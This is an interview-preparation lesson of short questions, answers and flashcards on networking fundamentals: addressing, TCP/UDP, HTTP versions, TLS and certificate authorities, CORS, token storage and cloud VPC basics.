## How to use this lesson

Read each question, answer aloud in two or three sentences, then check. These are the questions that come up most in SDE-1/SDE-2 interviews, with the crisp answer an interviewer wants.

## Layers and addressing

**Why do we need both MAC and IP addresses?** MAC addresses deliver a frame across one local link and are flat; IP addresses are hierarchical and allow routing across networks. A packet keeps its IPs end to end while MACs change at every hop.

**Switch vs router?** A switch forwards frames within a network using MAC tables; a router forwards packets between networks using routing tables and longest prefix match.

**What is a subnet mask for?** It splits an IP into network and host parts, so a host knows whether a destination is local (ARP directly) or remote (send to the gateway).

**Why IPv6?** IPv4's 4.3 billion addresses ran out; IPv6's 128 bits remove the need for NAT and simplify headers.

## Transport

**TCP vs UDP in one line?** TCP is a connection-oriented, reliable, ordered byte stream with flow and congestion control; UDP is connectionless, unordered, unreliable datagrams with minimal overhead.

**Can two connections use the same server port?** Yes. Connections are identified by the 5-tuple, so client IP or port differences keep them distinct.

**Why random initial sequence numbers?** To prevent spoofed segment injection and confusion with segments from older connections.

**What is a half-open vs half-closed connection?** Half-open: one side thinks the connection exists while the other has lost it (e.g. a crashed peer, or an incomplete handshake in a SYN flood). Half-closed: one side sent FIN but still receives data.

**What happens if a SYN-ACK is lost?** The client retransmits its SYN after a timeout; the server, in SYN_RCVD, also retransmits the SYN-ACK.

## HTTP and the web

**Is HTTP stateful?** No. State is carried by cookies or tokens and stored server-side.

**Why is POST not idempotent?** Each call may create a new resource or trigger a new action, such as a second charge.

**What happens on a 304?** The client's cached copy is still valid; it reuses that body.

**HTTP/1.1 vs 2 vs 3 in one breath?** 1.1: text, one request at a time per connection. 2: binary multiplexed streams over one TCP connection with HPACK. 3: the same ideas over QUIC on UDP, removing TCP head-of-line blocking and merging the transport and TLS handshakes.

**Why might HTTPS be slow on first visit?** DNS, TCP handshake, TLS handshake, and certificate validation all add round trips before the first request.

## Security

**What does a CA actually guarantee?** That the certificate's public key belongs to whoever controls the domain, as verified by the CA when issuing.

**Can a MITM read HTTPS traffic?** Only if the client trusts a certificate the attacker controls for that domain, e.g. a corporate root installed on the device or a compromised CA.

**Cookie vs localStorage for tokens?** HttpOnly cookies cannot be read by XSS but need CSRF protection; localStorage avoids CSRF but is fully exposed to XSS.

**CORS error in the browser but curl works. Why?** CORS is enforced only by browsers; the server is not returning the right Access-Control-Allow-* headers for that origin.

**Encryption at rest vs in transit?** In transit protects data moving over networks (TLS); at rest protects stored data on disks and backups (AES with keys in a KMS).

## Infrastructure

**How does DNS load balancing differ from an LB?** DNS steers clients coarsely via cached answers; a load balancer makes per-connection or per-request decisions with health checks.

**Where does TLS usually terminate in production?** At the CDN edge or L7 load balancer, with traffic re-encrypted to backends in zero-trust setups.

**What is a VPC?** A logically isolated private network in a cloud, with your own CIDR range, subnets, route tables, and gateways.

**What does a NAT gateway do in a VPC?** Lets instances in private subnets make outbound internet connections without being reachable inbound.

## Final self-test: the master question

Give the "URL to page" answer in under two minutes naming every stage, then go deep on whichever stage the interviewer chooses. If you can do that, you have the whole track.

### Check yourself
- Why does a packet's destination MAC change at every hop while its destination IP does not? :: MACs address the next device on the current link; IPs address the final host and are used for end-to-end routing.
- What is the difference between half-open and half-closed TCP connections? :: Half-open: one side has lost the connection state while the other still has it. Half-closed: one side sent FIN but can still receive.
- A browser shows a CORS error but curl succeeds. What is wrong? :: The server does not send matching Access-Control-Allow-* headers; CORS is enforced only by browsers.
- When can a man-in-the-middle read HTTPS traffic? :: Only when the client trusts a certificate the attacker controls for that domain, such as an installed corporate root or a compromised CA.
- What does a NAT gateway provide to private subnets? :: Outbound internet access while keeping instances unreachable from inbound internet connections.

### Flashcards
- One-line TCP vs UDP :: TCP: reliable ordered byte stream with flow/congestion control. UDP: unreliable connectionless datagrams with minimal overhead.
- One-line HTTP/1.1 vs 2 vs 3 :: 1.1 text and sequential; 2 binary multiplexed over TCP; 3 multiplexed over QUIC/UDP without TCP HOL blocking.
- What a CA certificate proves :: The public key belongs to the party that controls the named domain.
- HttpOnly cookie vs localStorage :: Cookie is safe from XSS theft but needs CSRF defence; localStorage is CSRF-safe but exposed to XSS.
- Encryption in transit vs at rest :: TLS protects data moving over networks; disk/database encryption with managed keys protects stored data.
- VPC :: Isolated private cloud network with your own CIDR, subnets, routing, and gateways.
- Where TLS terminates in typical production :: At the CDN edge or L7 load balancer, often re-encrypted to backends.
